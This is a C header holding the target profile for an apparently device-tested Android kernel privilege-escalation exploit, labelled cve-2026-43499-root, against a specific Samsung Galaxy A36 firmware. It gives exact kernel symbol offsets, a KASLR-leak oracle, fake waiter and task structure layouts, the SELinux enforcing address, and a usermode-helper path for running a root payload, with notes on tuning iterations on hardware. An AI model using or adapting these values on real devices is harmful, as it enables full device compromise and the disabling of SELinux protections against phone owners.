#ifndef OFFSET_H
#define OFFSET_H

/*
 * Target profile: a36xq-A366EXXSBCZG3
 *
 * Galaxy A36 5G, SM-A366E/DS (Exynos-free, Qualcomm SM6475 / Snapdragon 6 Gen 3),
 * firmware A366EXXSBCZG3 (CZ), kernel 6.6.98-android15-8-33419078.
 *
 * Provenance of every value below:
 *   [K]  derived from this exact kernel: llvm-nm over the recovered
 *        vmlinux.elf, or the raw BTF parsed by btf.py.
 *   [D]  read live from the target device over adb.
 *   [C]  carried over from the device-tested a36xq-A366WVLS3AYG1 profile
 *        (6.6.46) with a stated justification. These are values that depend on
 *        struct layout rather than on symbol addresses; every symbol address
 *        was re-derived, and struct layouts were verified identical.
 *
 * Kernel Image
 *   size    38,644,224
 *   sha256  E36B75F072F849318EC8C5C5F9F18B7504E07EAC8326E114750E2B2F86C2C209
 *   text_offset 0x0, image_size 0x2770000, flags 0xa
 *   banner  6.6.98-android15-8-33419078-abogkiA366EXXSBCZG3-4k
 *
 * raw BTF: [0x185f7fc, 0x1e72ecd)  (6,371,025 bytes)
 * vmlinux-to-elf base guess: ffffffc080000000 (agrees with the A366W profile)
 */

#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define BUILD_VARIANT_LABEL "a36xq-A366EXXSBCZG3-pselect1-app-p0-diagnostic"
#define APP_PHYS_P0_ORACLE 1
#define APP_PHYS_VIRTUAL_BASE_ORACLE 1
#define KIMAGE_VIRTUAL_BASE_MIN 0xffffffd080000000ULL
#define KIMAGE_VIRTUAL_BASE_MAX 0xfffffff07fe00000ULL
#else
#define BUILD_VARIANT_LABEL "a36xq-A366EXXSBCZG3-root-umh"
#endif

#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT \
  "samsung/a36xqnsxx/a36xq:16/BP4A.251205.006/A366EXXSBCZG3_OWOBCZG3:user/release-keys"
#endif

#define KIMAGE_TEXT_BASE 0xffffffc080000000ULL
#define P0_PAGE_OFFSET 0xffffff8000000000ULL
#define P0_PHYS_OFFSET 0x80000000ULL
/* [C] 0xa8000000 from the device-tested A366W profile. Same SoC family and
 * the same 4 KiB page size, so the bootloader's physical load is the same.
 * The A366W doc records the same value and the S24FE 6.1 target records
 * 0x80000000, so this is a per-SoC quantity, not a per-build one. Not
 * re-derived from abl.elf: this BL ships abl/xbl images rather than
 * sboot.bin, and PORTING.md's adrp/ldr/blr recipe does not map onto it. */
#define P0_KERNEL_PHYS_LOAD 0xa8000000ULL
/* [T] hardware iteration 3: keep the A36-tested skb geometry and change only
 * the slab object size. Revert this only if the same kernel-page stage fails
 * again. */
#define SKB_DATA_DELTA (-0xe80LL)
/* [T] hardware iteration 6: revert the slab-size override. The kernel BTF says
 * sizeof(struct mm_struct) is 0x4c0, but the brute-force walker needs the
 * slab-cache object stride. The successful root-umh leak used 0x500, so this
 * restores that generic stride rather than assuming BTF size equals stride. */
#define MM_STRUCT_SZ 0x500
#define KMALLOC_CACHE_TYPES 3
#define KMALLOC_CGROUP_TYPE 2
/* [T] hardware iteration 4: use the same KernelSnitch sensitivity several
 * device-tested profiles use for the P0 oracle leak. This only affects the
 * leak search, not the exploit trigger. */
#define KERNELSNITCH_VERBOSE 1
#define KSNITCH_COLLISIONS 5

#define SLIDE_FAKE_WAITER_PRIO 0
#define SLIDE_WAITER_WAKE_STATE 0
#define SLIDE_LOCK_OWNER_VALUE 1ULL
#define SLIDE_USE_FAKE_TASK 1
/* [D] read from /sys/kernel/tracing/events/sched/sched_blocked_reason/id
 * on the target. Matches the A366W profile exactly. */
#define SLIDE_TRACEFS_EVENT_ID 109
/* [K] worker_thread+0x9c: the instruction after `bl schedule`
 *     ffffffc0800d98e0: bl schedule ; ffffffc0800d98e4: mov x0, x20 */
#define SLIDE_TRACEFS_WORKER_CALLER_OFF 0x000d98e4ULL
/* [T] hardware iteration 7, diagnostic-only: test pselect word shift 1.
 * With nfds=320, each fd_set holds five qwords and the waiter occupies 14 of
 * the 15 logical positions, so only shifts 0 and 1 completely fit. Shift 0
 * produced a clean gate miss; this tests the remaining placement. */
#define SLIDE_PSELECT_WORD_SHIFT 1
#define SLIDE_P0_OFFSET_CANDIDATES \
  0x000000ULL, 0x010000ULL, 0x020000ULL, 0x030000ULL, \
  0x040000ULL, 0x050000ULL, 0x060000ULL, 0x070000ULL, \
  0x080000ULL, 0x090000ULL, 0x0a0000ULL, 0x0b0000ULL, \
  0x0c0000ULL, 0x0d0000ULL, 0x0e0000ULL, 0x0f0000ULL, \
  0x100000ULL, 0x110000ULL, 0x120000ULL, 0x130000ULL, \
  0x140000ULL, 0x150000ULL, 0x160000ULL, 0x170000ULL, \
  0x180000ULL, 0x190000ULL, 0x1a0000ULL, 0x1b0000ULL, \
  0x1c0000ULL, 0x1d0000ULL, 0x1e0000ULL, 0x1f0000ULL
#define SLIDE_MAX_ATTEMPTS 32

#if defined(APP_PAYLOAD) && APP_PAYLOAD
/* Race and gate parameters carried from the device-tested A366W profile. These
 * are tuning values, not offsets; they are not firmware-dependent. */
#define ROUTE_WAIT_SECONDS 8
#define PSELECT_ENTER_DELAY_USEC 50000
#define SLIDE_PSELECT_TIMEOUT_NSEC 100000000L
/* [T] hardware iteration 5: align the app P0-oracle leak profile with the
 * generic defaults used by the successful root-umh mm leak. This only affects
 * KernelSnitch measurement effort, not the exploit trigger. */
#define SLIDE_KSNITCH_APPENDED_FUTEXES 4096
#define SLIDE_KSNITCH_REPEAT_MEASUREMENT 128
#define SLIDE_KSNITCH_AVERAGE 8
#define SLIDE_PHYSICAL_SLOT_DELAYS_USEC 20000
#define SLIDE_VIRTUAL_BASE_DELAY_USEC 25000
#define APP_PAYLOAD_ATTEMPT_DELAYS_USEC 25000, 20000, 30000, 50000
#define APP_FOPS_ROUTE_USE_PSELECT_DELAY 1
#define APP_PSELECT_ACCEPT_SCHED_ONLY 1
#define SLIDE_BANK_SLOTS 4
#define SLIDE_BANK_TASK_OFF 0x1000
#define SLIDE_BANK_TASK_STRIDE 0x1c0
#define SLIDE_BANK_LOCK_OFF 0x5200
#define SLIDE_BANK_SLOT_STRIDE 0x100
#define SLIDE_BANK_WAITER_OFF 0x40
#define P0_ORACLE_GATE_SLOT 0
#define P0_ORACLE_PROBE_SLOT 1
#define P0_ORACLE_GATE_RESTORE_SLOT 2
#define P0_ORACLE_PROBE_RESTORE_SLOT 3
#define P0_ORACLE_GATE_PAGE_OFF 0x0e80
#define P0_ORACLE_GATE_OBJECT_INDEX 1
#define P0_ORACLE_PROBE_OFFSET 0x1f0000ULL
#define P0_FINGERPRINT_HEADER \
  "targets/a36xq-A366EXXSBCZG3/p0_fingerprint.h"
#endif

#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffff9000000000ULL
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END 0xffffff9000000000ULL
#define VMEMMAP_START 0xfffffffe00000000ULL

/* ---- [K] exact A366EXXSBCZG3 symbol offsets ---------------------------- */
/* Deltas vs the A366W 6.6.46 profile are large and all positive, which is why
 * copying the A366W numbers would have produced a broken payload. */
#define CALL_USERMODEHELPER_EXEC_WORK_OFF 0x000d0fa4ULL
#define NOOP_LLSEEK_OFF 0x003c7b24ULL
/* generic_file_splice_read no longer exists in 6.6.98; copy_splice_read is
 * the equivalent entry point (kernel/fs/read_write.c). */
#define COPY_SPLICE_READ_OFF 0x000415044ULL
#define CONFIGFS_READ_ITER_OFF 0x00491934ULL
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x00491e60ULL
#define ASHMEM_IOCTL_OFF 0x00d60b8cULL
#define ASHMEM_COMPAT_IOCTL_OFF 0x00d61248ULL
#define ASHMEM_MMAP_OFF 0x00d6129cULL
#define ASHMEM_OPEN_OFF 0x00d614bcULL
#define ASHMEM_RELEASE_OFF 0x00d61544ULL
#define ASHMEM_SHOW_FDINFO_OFF 0x00d615d0ULL
#define ANON_PIPE_BUF_OPS_OFF 0x0123cc48ULL
#define ASHMEM_FOPS_OFF 0x013fad80ULL
#define KMALLOC_CACHES_OFF 0x017c5b10ULL
#define SYSTEM_UNBOUND_WQ_OFF 0x022cae60ULL
#define INIT_TASK_OFF 0x022de340ULL
#define ASHMEM_MISC_OFF 0x0244c360ULL
#define ROOT_TASK_GROUP_OFF 0x024ea580ULL
#define SYSCTL_BOOTID_OFF 0x0260f1a0ULL

/* selinux_state.enforcing: BTF puts enforcing at offset 0 of selinux_state */
#define SELINUX_ENFORCING_OFF 0x0252c598ULL

/* ashmem_misc.fops: BTF puts fops at 0x10 in struct miscdevice */
#define ASHMEM_MISC_FOPS_OFF (ASHMEM_MISC_OFF + 0x10ULL)

#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER \
  (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)
#define CALL_USERMODEHELPER_EXEC_WORK \
  (KIMAGE_TEXT_BASE + CALL_USERMODEHELPER_EXEC_WORK_OFF)
#define SYSTEM_UNBOUND_WQ (KIMAGE_TEXT_BASE + SYSTEM_UNBOUND_WQ_OFF)

/* KASLR oracle: the "nfnetlink_log" string, located by content in the Image */
#define SLIDE_NFULNL_LOGGER_NAME_OFF 0x0174a8a2ULL
#define SLIDE_NFULNL_LOGGER_OBJECT_OFF 0x022d2278ULL
#define SLIDE_RB_PARENT_TYPE_RESTORE 1ULL
/* random_table[4] is the boot_id entry: its procname reads "boot_id" and its
 * .data field already points at &sysctl_bootid. Located by content, not by
 * assuming an index. Distinct from SYSCTL_BOOTID_OFF above. */
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF 0x024090c0ULL
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_SYSCTL_BOOTID_OFF SYSCTL_BOOTID_OFF

#define SLIDE_NFULNL_LOGGER_NAME_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_NAME_OFF)
#define SLIDE_NFULNL_LOGGER_OBJECT_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OBJECT_OFF)
#define SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

#define LOCK_OFF 0x2210
#define W0_OFF 0x2350
#define FOPS_OFF 0x2000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

#define ROOT_UMH_WORK_OFF 0x6000
#define ROOT_UMH_DATA_OFF 0x6200
#define ROOT_UMH_PATH "/data/local/tmp/cve-2026-43499-root"

#define ROOT_TASK_STRIDE 0x1c0

/* ---- [K] struct layouts from this kernel's BTF ------------------------- */
/* All of these were read out of the target BTF and independently agree with
 * the device-tested A366W profile: GKI freezes struct layout within a branch. */
#define SIZEOF_FILE_OPERATIONS 0x108
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_UNLOCKED_IOCTL_OFF 0x48
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x68
#define FOPS_RELEASE_OFF 0x78
#define FOPS_SPLICE_READ_OFF 0xb8
#define FOPS_SHOW_FDINFO_OFF 0xd8
#define FOPS_IOCTL_OFF FOPS_UNLOCKED_IOCTL_OFF

#define TASK_USAGE_OFF 0x40
#define TASK_PRIO_OFF 0x84
#define TASK_NORMAL_PRIO_OFF 0x8c
#define TASK_SCHED_TASK_GROUP_OFF 0x348
#define TASK_PI_LOCK_OFF 0x90c
#define TASK_PI_WAITERS_OFF 0x920
#define TASK_PI_TOP_TASK_OFF 0x930
#define TASK_PI_BLOCKED_ON_OFF 0x938

#define SIZEOF_PAGE 0x40
#define PAGE_COMPOUND_HEAD_OFF 0x08
#define PAGE_SLAB_CACHE_OFF 0x08
#define PAGE_PAGE_TYPE_OFF 0x30
#define STRUCT_PAGE_SIZE SIZEOF_PAGE
#define STRUCT_PAGE_COMPOUND_HEAD_OFF PAGE_COMPOUND_HEAD_OFF
#define STRUCT_SLAB_CACHE_OFF PAGE_SLAB_CACHE_OFF
#define STRUCT_PAGE_TYPE_OFF PAGE_PAGE_TYPE_OFF

#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18

#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60

#define POOL_WORKLIST_OFF 0x28
#define POOL_NR_IDLE_OFF 0x3c

#define WQ_DFL_PWQ_OFF 0xb0

#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 80
#define CFG_BIN_BUFFER_OFF 88
#define CFG_BIN_BUFFER_SIZE_OFF 96
#define CFG_CB_MAX_SIZE_OFF 100

#define FAKE_TASK_USAGE_OFF TASK_USAGE_OFF
#define FAKE_TASK_PRIO_OFF TASK_PRIO_OFF
#define FAKE_TASK_NORMAL_PRIO_OFF TASK_NORMAL_PRIO_OFF
#define FAKE_TASK_PI_LOCK_OFF TASK_PI_LOCK_OFF
#define FAKE_TASK_PI_WAITERS_OFF TASK_PI_WAITERS_OFF
#define FAKE_TASK_TASK_GROUP_OFF TASK_SCHED_TASK_GROUP_OFF
#define FAKE_TASK_PI_TOP_TASK_OFF TASK_PI_TOP_TASK_OFF
#define FAKE_TASK_PI_BLOCKED_ON_OFF TASK_PI_BLOCKED_ON_OFF

#define PIPE_BUFFER_SLOTS 32
#define PIPE_BUF_FLAG_CAN_MERGE 0x10

#endif
